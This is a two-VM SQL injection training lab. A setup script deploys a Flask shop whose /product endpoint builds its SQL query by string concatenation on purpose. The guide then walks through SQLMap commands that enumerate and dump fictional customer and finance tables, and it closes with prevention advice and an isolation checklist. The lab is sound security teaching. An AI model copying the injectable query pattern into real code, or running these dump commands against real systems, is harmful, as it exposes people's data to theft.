# SQL Injection & SQLMap Awareness Lab
### Two-VM Practical Training Guide (Amazon Linux 2023)

> **Scope & Authorization Notice**
> This lab is for **authorized, isolated training environments only** (private VPC / lab subnet, no public exposure beyond trainer-controlled access). Do not point SQLMap or any scanning tool at systems you do not own or have explicit written permission to test. Both VMs should be placed in a security group that only allows traffic between the two VMs and the trainer's management IP.

---

## Lab Topology

| VM | Role | OS | Storage | Port |
|---|---|---|---|---|
| VM 1 | Web Application Server (Juice-Shop-style demo shop) | Amazon Linux 2023 | 8 GB | 5000 |
| VM 2 | Cybersecurity Training Machine (SQLMap client) | Amazon Linux 2023 | 8 GB | — |

Security Group Rule: Allow TCP 5000 **only** from VM 2's private IP and the trainer's IP.

---

# PART 1 — VM 1: Web Application Server

## 1.1 Single Installation & Deployment Script

Transfer this file to VM1 (use `scp`/`nano`, don't paste line-by-line into an interactive shell — special characters like `!` get mangled by bash history expansion). The script auto-cleans any previous install before deploying fresh, so it is safe to re-run anytime. Save as `setup_vm1.sh`, then run:

```bash
chmod +x setup_vm1.sh
sudo bash setup_vm1.sh
```

```bash
#!/bin/bash
# =========================================================
# VM1 - Web Application Server Setup Script
# Amazon Linux 2023 | Juice-Shop-style Demo App | Port 5000
# This script is SAFE TO RE-RUN: it first removes any
# previous install (old service, old app folder, old
# databases) before deploying a fresh copy.
# =========================================================
set -e

echo "[0/8] Cleaning up any previous installation (safe if nothing exists)..."
sudo systemctl stop shopapp 2>/dev/null || true
sudo systemctl disable shopapp 2>/dev/null || true
sudo rm -f /etc/systemd/system/shopapp.service
sudo systemctl daemon-reload 2>/dev/null || true
sudo rm -rf /home/ec2-user/shopapp

# Kill anything still bound to port 5000 (leftover old Flask process)
sudo fuser -k 5000/tcp 2>/dev/null || true

# Drop old databases so seeded data starts fresh (only runs if MariaDB is already up)
sudo systemctl start mariadb 2>/dev/null || true
sudo mysql -e "DROP DATABASE IF EXISTS shopping_db; DROP DATABASE IF EXISTS finance_db;" 2>/dev/null || true

echo "[1/8] Updating system packages..."
sudo dnf update -y

echo "[2/8] Installing Python, pip, and MariaDB (persistent storage engine)..."
sudo dnf install -y python3 python3-pip mariadb105-server git

echo "[3/8] Enabling and starting MariaDB (data persists across reboot)..."
sudo systemctl enable mariadb
sudo systemctl start mariadb

echo "[4/8] Installing Flask and MySQL connector..."
pip3 install flask pymysql cryptography

echo "[5/8] Creating databases, tables, and predefined records..."
sudo mysql <<'EOF'
CREATE DATABASE IF NOT EXISTS shopping_db;
CREATE DATABASE IF NOT EXISTS finance_db;

-- ---------------- shopping_db ----------------
USE shopping_db;

CREATE TABLE IF NOT EXISTS customers (
    id INT PRIMARY KEY AUTO_INCREMENT,
    name VARCHAR(50),
    email VARCHAR(50),
    phone VARCHAR(20),
    city VARCHAR(50)
);

CREATE TABLE IF NOT EXISTS products (
    id INT PRIMARY KEY AUTO_INCREMENT,
    name VARCHAR(50),
    category VARCHAR(50),
    price DECIMAL(10,2),
    stock INT
);

CREATE TABLE IF NOT EXISTS orders (
    id INT PRIMARY KEY AUTO_INCREMENT,
    customer_id INT,
    product_id INT,
    quantity INT,
    order_date DATE
);

INSERT INTO customers (name,email,phone,city) VALUES
('John Miller','john.miller@mail.com','9876543210','New York'),
('Sarah Lee','sarah.lee@mail.com','9876543211','Chicago'),
('David Kim','david.kim@mail.com','9876543212','Boston'),
('Emma Davis','emma.davis@mail.com','9876543213','Seattle'),
('Michael Scott','michael.scott@mail.com','9876543214','Denver');

INSERT INTO products (name,category,price,stock) VALUES
('Wireless Mouse','Electronics',15.99,120),
('Office Chair','Furniture',89.50,40),
('Bluetooth Speaker','Electronics',45.00,75),
('Running Shoes','Footwear',59.99,60),
('Desk Lamp','Home',22.30,90);

INSERT INTO orders (customer_id,product_id,quantity,order_date) VALUES
(1,1,2,'2024-01-10'),
(2,2,1,'2024-02-14'),
(3,3,3,'2024-03-05'),
(4,4,1,'2024-04-21'),
(5,5,4,'2024-05-18');

-- ---------------- finance_db ----------------
USE finance_db;

CREATE TABLE IF NOT EXISTS payments (
    id INT PRIMARY KEY AUTO_INCREMENT,
    customer_name VARCHAR(50),
    amount DECIMAL(10,2),
    method VARCHAR(30),
    payment_date DATE
);

CREATE TABLE IF NOT EXISTS invoices (
    id INT PRIMARY KEY AUTO_INCREMENT,
    invoice_no VARCHAR(20),
    customer_name VARCHAR(50),
    total DECIMAL(10,2),
    status VARCHAR(20)
);

CREATE TABLE IF NOT EXISTS transactions (
    id INT PRIMARY KEY AUTO_INCREMENT,
    txn_ref VARCHAR(30),
    account_no VARCHAR(20),
    amount DECIMAL(10,2),
    txn_type VARCHAR(20)
);

INSERT INTO payments (customer_name,amount,method,payment_date) VALUES
('John Miller',31.98,'Credit Card','2024-01-10'),
('Sarah Lee',89.50,'PayPal','2024-02-14'),
('David Kim',135.00,'Debit Card','2024-03-05'),
('Emma Davis',59.99,'Credit Card','2024-04-21'),
('Michael Scott',89.20,'Net Banking','2024-05-18');

INSERT INTO invoices (invoice_no,customer_name,total,status) VALUES
('INV-1001','John Miller',31.98,'Paid'),
('INV-1002','Sarah Lee',89.50,'Paid'),
('INV-1003','David Kim',135.00,'Pending'),
('INV-1004','Emma Davis',59.99,'Paid'),
('INV-1005','Michael Scott',89.20,'Pending');

INSERT INTO transactions (txn_ref,account_no,amount,txn_type) VALUES
('TXN-9001','ACC-50001',31.98,'Debit'),
('TXN-9002','ACC-50002',89.50,'Debit'),
('TXN-9003','ACC-50003',135.00,'Debit'),
('TXN-9004','ACC-50004',59.99,'Debit'),
('TXN-9005','ACC-50005',89.20,'Debit');
EOF

echo "[6/8] Creating application database user..."
sudo mysql -e "CREATE USER IF NOT EXISTS 'shopuser'@'localhost' IDENTIFIED BY 'ShopPass123#';
GRANT ALL PRIVILEGES ON shopping_db.* TO 'shopuser'@'localhost';
GRANT ALL PRIVILEGES ON finance_db.* TO 'shopuser'@'localhost';
FLUSH PRIVILEGES;"

echo "[7/8] Deploying the Juice-Shop-style demo shopping application..."
mkdir -p /home/ec2-user/shopapp
cat > /home/ec2-user/shopapp/app.py <<'PYEOF'
from flask import Flask, request, redirect, url_for
import pymysql

app = Flask(__name__)

def get_connection():
    return pymysql.connect(host='localhost', user='shopuser',
                            password='ShopPass123#', database='shopping_db')

BASE_STYLE = """
<style>
body { background:#1b1b1b; color:#eee; font-family:Arial, sans-serif; margin:0; }
nav { background:#b71c1c; padding:14px 30px; display:flex; justify-content:space-between; align-items:center; }
nav .logo { font-size:22px; font-weight:bold; color:#fff; }
nav a { color:#fff; text-decoration:none; margin-left:20px; font-size:14px; }
nav a:hover { text-decoration:underline; }
.container { padding:30px; }
h2 { color:#ff5252; }
.grid { display:grid; grid-template-columns:repeat(auto-fill, minmax(220px,1fr)); gap:20px; margin-top:20px; }
.card { background:#262626; border:1px solid #3a3a3a; border-radius:8px; padding:16px; }
.card h3 { margin:0 0 8px 0; color:#fff; }
.card p { margin:4px 0; color:#bbb; font-size:14px; }
.price { color:#ff8a65; font-weight:bold; font-size:16px; }
.btn { display:inline-block; margin-top:10px; background:#b71c1c; color:#fff; padding:6px 12px;
       border-radius:4px; text-decoration:none; font-size:13px; }
.btn:hover { background:#d32f2f; }
form { background:#262626; padding:20px; border-radius:8px; max-width:400px; }
input { width:100%; padding:8px; margin:6px 0 14px 0; border:1px solid #444; border-radius:4px;
        background:#1b1b1b; color:#eee; box-sizing:border-box; }
label { font-size:13px; color:#bbb; }
table { width:100%; border-collapse:collapse; margin-top:15px; }
th, td { border:1px solid #3a3a3a; padding:8px; text-align:left; font-size:14px; }
th { background:#2a2a2a; color:#ff8a65; }
</style>
"""

NAV = """
<nav>
  <div class="logo">JuicyCart</div>
  <div>
    <a href="/">Shop</a>
    <a href="/register">Register</a>
    <a href="/customers">Customers</a>
  </div>
</nav>
"""

@app.route('/')
def home():
    conn = get_connection()
    cursor = conn.cursor()
    cursor.execute("SELECT id, name, category, price, stock FROM products")
    products = cursor.fetchall()
    cards = ""
    for p in products:
        cards += f"""
        <div class="card">
          <h3>{p[1]}</h3>
          <p>Category: {p[2]}</p>
          <p class="price">${p[3]}</p>
          <p>Stock: {p[4]}</p>
          <a class="btn" href="/product?id={p[0]}">View</a>
        </div>"""
    return f"""
    {BASE_STYLE}{NAV}
    <div class="container">
      <h2>Welcome to JuicyCart</h2>
      <p>Demo shopping catalog for SQL injection training.</p>
      <div class="grid">{cards}</div>
    </div>
    """

# Deliberately vulnerable endpoint for SQL injection training.
# User input is concatenated directly into the query (no parameterization).
@app.route('/product')
def product():
    pid = request.args.get('id', '1')
    conn = get_connection()
    cursor = conn.cursor()
    query = "SELECT id, name, category, price, stock FROM products WHERE id = " + pid
    try:
        cursor.execute(query)
        rows = cursor.fetchall()
        rows_html = "".join(
            f"<tr><td>{r[0]}</td><td>{r[1]}</td><td>{r[2]}</td><td>${r[3]}</td><td>{r[4]}</td></tr>"
            for r in rows
        )
        return f"""
        {BASE_STYLE}{NAV}
        <div class="container">
          <h2>Product Detail</h2>
          <table>
            <tr><th>ID</th><th>Name</th><th>Category</th><th>Price</th><th>Stock</th></tr>
            {rows_html}
          </table>
        </div>
        """
    except Exception as e:
        return f"{BASE_STYLE}{NAV}<div class='container'><p style='color:#ff5252'>Error: {e}</p></div>"

# Registration form so students can add their own name/email/phone/city
# into the customers table (safe, parameterized insert).
@app.route('/register', methods=['GET', 'POST'])
def register():
    message = ""
    if request.method == 'POST':
        name = request.form.get('name', '')
        email = request.form.get('email', '')
        phone = request.form.get('phone', '')
        city = request.form.get('city', '')
        conn = get_connection()
        cursor = conn.cursor()
        cursor.execute(
            "INSERT INTO customers (name, email, phone, city) VALUES (%s, %s, %s, %s)",
            (name, email, phone, city)
        )
        conn.commit()
        return redirect(url_for('customers'))
    return f"""
    {BASE_STYLE}{NAV}
    <div class="container">
      <h2>Register New Customer</h2>
      <form method="POST">
        <label>Name</label>
        <input type="text" name="name" required>
        <label>Email</label>
        <input type="email" name="email" required>
        <label>Phone</label>
        <input type="text" name="phone" required>
        <label>City</label>
        <input type="text" name="city" required>
        <button class="btn" type="submit">Add Customer</button>
      </form>
      <p>{message}</p>
    </div>
    """

# List customers, including newly registered ones, for verification.
@app.route('/customers')
def customers():
    conn = get_connection()
    cursor = conn.cursor()
    cursor.execute("SELECT id, name, email, phone, city FROM customers")
    rows = cursor.fetchall()
    rows_html = "".join(
        f"<tr><td>{r[0]}</td><td>{r[1]}</td><td>{r[2]}</td><td>{r[3]}</td><td>{r[4]}</td></tr>"
        for r in rows
    )
    return f"""
    {BASE_STYLE}{NAV}
    <div class="container">
      <h2>Registered Customers</h2>
      <table>
        <tr><th>ID</th><th>Name</th><th>Email</th><th>Phone</th><th>City</th></tr>
        {rows_html}
      </table>
    </div>
    """

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000)
PYEOF

echo "[8/8] Creating systemd service for persistence..."
sudo tee /etc/systemd/system/shopapp.service > /dev/null <<'SVC'
[Unit]
Description=Demo Shopping Flask App
After=network.target mariadb.service

[Service]
User=ec2-user
WorkingDirectory=/home/ec2-user/shopapp
ExecStart=/usr/bin/python3 /home/ec2-user/shopapp/app.py
Restart=always

[Install]
WantedBy=multi-user.target
SVC

sudo systemctl daemon-reload
sudo systemctl enable shopapp
sudo systemctl start shopapp

echo "=========================================================="
echo "Setup complete."
echo "Shop (Juice-Shop style): http://<VM1-Private-IP>:5000/"
echo "Register page:           http://<VM1-Private-IP>:5000/register"
echo "Customer list:           http://<VM1-Private-IP>:5000/customers"
echo "Vulnerable endpoint:     http://<VM1-Private-IP>:5000/product?id=1"
echo "=========================================================="
```

## 1.2 What Gets Created Automatically

| Database | Tables | Records per Table |
|---|---|---|
| `shopping_db` | customers, products, orders | 5 each (seeded automatically) |
| `finance_db` | payments, invoices, transactions | 5 each (seeded automatically) |

No manual data entry is required for the base dataset — the script inserts all records during setup, and MariaDB stores data persistently on disk (survives reboot).

## 1.3 New UI & Self-Registration

| Page | URL | What It Does |
|---|---|---|
| Shop (catalog grid) | `http://<VM1-Private-IP>:5000/` | Juice-Shop-style dark theme, product cards pulled from `products` table |
| Product Detail (vulnerable) | `http://<VM1-Private-IP>:5000/product?id=1` | Intentionally vulnerable — used for SQLMap training in Part 2 |
| Register | `http://<VM1-Private-IP>:5000/register` | Students fill Name / Email / Phone / City — inserted into `customers` table |
| Customer List | `http://<VM1-Private-IP>:5000/customers` | Shows all customers, including the 5 seeded ones and any newly registered by students |

Anything students add via `/register` shows up immediately in the `/customers` table and in later SQLMap dumps of `shopping_db -T customers` — demonstrating live, persistent data exposure.

---

# PART 2 — VM 2: Cybersecurity Training Machine

Format for every topic below: **Topic → Command → Purpose → Expected Output**

## 2.1 SQLMap Installation

**Command**
```bash
sudo dnf install -y python3 python3-pip git && sudo pip3 install sqlmap
```
**Purpose:** Install SQLMap and dependencies on Amazon Linux 2023.
**Expected Output:**
```
Successfully installed sqlmap-1.8.x
```

Alternative (GitHub source install):
```bash
git clone --depth 1 https://github.com/sqlmapproject/sqlmap.git sqlmap-dev
```
**Purpose:** Get the latest development version directly from source.
**Expected Output:** `Cloning into 'sqlmap-dev'... done.`

---

## 2.2 Verify Version

**Command**
```bash
sqlmap --version
```
**Purpose:** Confirm SQLMap is installed and check its version.
**Expected Output:**
```
1.8.11.3#dev
```

---

## 2.3 View Help Menu

**Command**
```bash
sqlmap -h
```
**Purpose:** List all basic options and switches available.
**Expected Output:** A categorized list of options (Target, Request, Injection, Detection, Techniques, Enumeration, etc.)

---

## 2.4 Specify Target URL

**Command**
```bash
sqlmap -u "http://<VM1-Private-IP>:5000/product?id=1"
```
**Purpose:** Define the vulnerable web application endpoint to test.
**Expected Output:**
```
[INFO] testing connection to the target URL
[INFO] testing if the target URL content is stable
```

---

## 2.5 Parameter Selection

**Command**
```bash
sqlmap -u "http://<VM1-Private-IP>:5000/product?id=1" -p id
```
**Purpose:** Tell SQLMap exactly which parameter (`id`) to test for injection.
**Expected Output:**
```
[INFO] testing 'id' parameter
[INFO] GET parameter 'id' appears to be injectable
```

---

## 2.6 Confirm Injection Point

**Command**
```bash
sqlmap -u "http://<VM1-Private-IP>:5000/product?id=1" -p id --batch
```
**Purpose:** Run in non-interactive mode and confirm the injection vulnerability.
**Expected Output:**
```
sqlmap identified the following injection point(s):
Parameter: id (GET)
    Type: boolean-based blind
    Type: AND/OR time-based blind
    Type: UNION query
```

---

## 2.7 Database Identification (`--dbs`)

**Command**
```bash
sqlmap -u "http://<VM1-Private-IP>:5000/product?id=1" -p id --dbs
```
**Purpose:** Enumerate all databases accessible through the vulnerable parameter — **without needing valid database credentials**, since the web app's own DB session is being hijacked via the query.
**Expected Output (simulated):**
```
available databases [4]:
[*] finance_db
[*] information_schema
[*] mysql
[*] shopping_db
```

---

## 2.8 Table Enumeration (`--tables`)

**Command**
```bash
sqlmap -u "http://<VM1-Private-IP>:5000/product?id=1" -p id -D shopping_db --tables
```
**Purpose:** List all tables inside the `shopping_db` database.
**Expected Output (simulated):**
```
Database: shopping_db
[3 tables]
+-----------+
| customers |
| orders    |
| products  |
+-----------+
```

**Command**
```bash
sqlmap -u "http://<VM1-Private-IP>:5000/product?id=1" -p id -D finance_db --tables
```
**Purpose:** List all tables inside the `finance_db` database.
**Expected Output (simulated):**
```
Database: finance_db
[3 tables]
+--------------+
| invoices     |
| payments     |
| transactions |
+--------------+
```

---

## 2.9 Column Enumeration (`--columns`)

**Command**
```bash
sqlmap -u "http://<VM1-Private-IP>:5000/product?id=1" -p id -D shopping_db -T customers --columns
```
**Purpose:** Reveal column names and data types inside the `customers` table.
**Expected Output (simulated):**
```
Table: customers
[5 columns]
+-------+-------------+
| Column| Type        |
+-------+-------------+
| id    | int         |
| name  | varchar(50) |
| email | varchar(50) |
| phone | varchar(20) |
| city  | varchar(50) |
+-------+-------------+
```

---

## 2.10 Data Exposure (`--dump`)

**Command**
```bash
sqlmap -u "http://<VM1-Private-IP>:5000/product?id=1" -p id -D shopping_db -T customers --dump
```
**Purpose:** Extract and display the actual row data stored in the table — including the 5 seeded records **and** any records students added through `/register`.
**Expected Output (simulated — matches VM1 seeded data; new rows appear below row 5 after registration):**
```
Database: shopping_db
Table: customers
[5 entries]
+----+----------------+----------------------------+------------+----------+
| id | name           | email                      | phone      | city     |
+----+----------------+----------------------------+------------+----------+
| 1  | John Miller    | john.miller@mail.com       | 9876543210 | New York |
| 2  | Sarah Lee      | sarah.lee@mail.com         | 9876543211 | Chicago  |
| 3  | David Kim      | david.kim@mail.com         | 9876543212 | Boston   |
| 4  | Emma Davis     | emma.davis@mail.com        | 9876543213 | Seattle  |
| 5  | Michael Scott  | michael.scott@mail.com     | 9876543214 | Denver   |
+----+----------------+----------------------------+------------+----------+
```

**Command**
```bash
sqlmap -u "http://<VM1-Private-IP>:5000/product?id=1" -p id -D finance_db -T transactions --dump
```
**Purpose:** Demonstrate that sensitive financial data is equally exposed if the app connects to `finance_db`.
**Expected Output (simulated):**
```
Database: finance_db
Table: transactions
[5 entries]
+----+-----------+------------+--------+----------+
| id | txn_ref   | account_no | amount | txn_type |
+----+-----------+------------+--------+----------+
| 1  | TXN-9001  | ACC-50001  | 31.98  | Debit    |
| 2  | TXN-9002  | ACC-50002  | 89.50  | Debit    |
| 3  | TXN-9003  | ACC-50003  | 135.00 | Debit    |
| 4  | TXN-9004  | ACC-50004  | 59.99  | Debit    |
| 5  | TXN-9005  | ACC-50005  | 89.20  | Debit    |
+----+-----------+------------+--------+----------+
```

---

## 2.11 Dump an Entire Database (`--dump-all`)

**Command**
```bash
sqlmap -u "http://<VM1-Private-IP>:5000/product?id=1" -p id -D finance_db --dump-all
```
**Purpose:** Extract every table and record inside `finance_db` in a single pass.
**Expected Output:** Combined dumps of `payments`, `invoices`, and `transactions`, as shown above.

---

## 2.12 Current DB User / Privileges (for context only)

**Command**
```bash
sqlmap -u "http://<VM1-Private-IP>:5000/product?id=1" -p id --current-user --is-dba
```
**Purpose:** Show that attackers can also learn about the web app's database account and privilege level — useful for understanding impact, even though this lab does not require any valid login.
**Expected Output (simulated):**
```
current user: 'shopuser@localhost'
current user is DBA: False
```

---

## 2.13 How Data Gets Exposed Without Credentials

* The Flask app (VM1) already holds a valid, logged-in database connection (`shopuser`).
* Because `/product?id=` builds the SQL query by **string concatenation** instead of using parameterized queries, any text sent in `id` becomes part of the SQL statement.
* SQLMap abuses this by injecting boolean/time/UNION-based payloads through that same parameter — reusing the app's own database session.
* Students (attackers in this simulation) never need `shopuser`'s password; they ride on the existing trusted connection.
* Note: the `/register` route is built with parameterized queries on purpose — it is **not** the vulnerable point. It exists so students can add their own data and then see it appear in the vulnerable `/product` endpoint's dumps, reinforcing that the flaw is in *how* a query is built, not *which* table holds the data.

---

## 2.14 SQL Injection Prevention

| Topic Name | Technique | Purpose | Expected Result |
|---|---|---|---|
| Parameterized Queries | Use `cursor.execute("...WHERE id=%s", (pid,))` | Separates code from data so input can't alter the query structure | SQLMap reports "not injectable" |
| Input Validation | Enforce expected type/format (e.g., integer-only `id`) | Rejects malicious characters early | Invalid input returns HTTP 400 |
| Least Privilege DB User | Grant only `SELECT` on required tables | Limits damage even if injection succeeds | No access to `finance_db` from shop app |
| Web Application Firewall (WAF) | Deploy ModSecurity / AWS WAF rules | Blocks known SQLi payload patterns | Suspicious requests get blocked/logged |
| Error Message Suppression | Disable detailed DB errors in production | Prevents attackers from learning DB structure via error-based techniques | Generic error page shown instead |

---

## 2.15 Reading a SQLMap Report

| Report Field | Meaning |
|---|---|
| `Parameter: id (GET)` | Confirms which input field is vulnerable |
| `Type: boolean-based blind` | Injection technique that succeeded |
| `Payload:` | Exact malicious string that triggered the behavior |
| `available databases` | Databases the session could enumerate |
| `[N entries]` | Row count extracted from a table |
| `current user is DBA: True/False` | Whether the compromised DB account has admin-level rights |

---

## 2.16 Lab Isolation & Ethics Checklist

- [ ] VM1 and VM2 are in a private subnet with no public internet exposure.
- [ ] Security group restricts port 5000 to VM2's IP and the trainer only.
- [ ] Students are informed this lab is for **authorized training use only**.
- [ ] No production credentials, real customer data, or real payment data is used (all records are fictional — seeded automatically or entered by students themselves via `/register`).
- [ ] VMs are terminated/reset after the training session ends.

---

### End of Lab Document
